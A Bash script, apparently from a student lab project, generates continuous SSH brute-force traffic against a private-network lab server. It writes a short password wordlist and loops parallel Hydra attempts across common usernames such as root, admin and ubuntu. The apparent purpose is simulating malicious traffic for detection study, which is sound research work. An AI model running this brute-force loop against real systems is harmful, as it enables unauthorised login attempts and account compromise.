#!/bin/bash
# ==============================================================================
# Script: traffic_generator_malicioso.sh
# Local de execução: VM cliente_externo (192.168.56.11)
# Função: Simula ataque contínuo de Brute Force SSH com Hydra
# Suporte a durações: 1h, 2h, 5h ou segundos
# ==============================================================================

parse_duration() {
    local input=$1
    case "$input" in
        1h|1H) echo 3600 ;;
        2h|2H) echo 7200 ;;
        5h|5H) echo 18000 ;;
        *)
            if [[ "$input" =~ ^[0-9]+$ ]]; then
                echo "$input"
            else
                echo 7200 # padrão 2 horas
            fi
            ;;
    esac
}

RAW_DURATION="${1:-2h}"
DURATION=$(parse_duration "$RAW_DURATION")
TARGET_SERVER="192.168.57.20"
SSH_PORT="22"
LOG_FILE="/tmp/traffic_malicioso_${RAW_DURATION}_$(date +%s).log"
END_TIME=$(($(date +%s) + DURATION))

# Criar wordlist rápida se não existir
WORDLIST="/tmp/ssh_passwords_tcc.txt"
cat << 'EOF' > "$WORDLIST"
123456
password
admin123
root2026
toor
qwerty
letmein
welcome
server2026
cisco
EOF

echo "=============================================================================="
echo " [GERADOR DE TRÁFEGO MALICIOSO - BRUTE FORCE SSH]"
echo " Servidor Alvo       : ${TARGET_SERVER}:${SSH_PORT}"
echo " Duração configurada : ${RAW_DURATION} (${DURATION} segundos)"
echo " Wordlist de senhas  : ${WORDLIST}"
echo " Log de execução     : ${LOG_FILE}"
echo "=============================================================================="
echo "Pressione Ctrl + C para interromper."
echo ""

trap "echo -e '\nTráfego malicioso interrompido pelo usuário.'; exit 0" SIGINT SIGTERM

ciclo=1
while [ $(date +%s) -lt $END_TIME ]; do
    AGORA=$(date '+%H:%M:%S')
    echo "[$AGORA] Ciclo $ciclo: Disparando rajada de tentativas Brute Force SSH..." | tee -a "$LOG_FILE"

    # Dispara hydra contra múltiplos usuários comuns em paralelo com timeout curto
    for user in root admin test suporte ubuntu vagrant; do
        timeout 6 hydra -I -s ${SSH_PORT} -l ${user} -P "$WORDLIST" -t 4 -W 1 ssh://${TARGET_SERVER} > /dev/null 2>&1 &
    done

    # Pausa curta para manter rajadas contínuas com alta frequência característica de bot
    sleep 2
    ((ciclo++))
done

echo ""
echo "✅ Geração de ataque Brute Force SSH concluída com sucesso (${RAW_DURATION})."

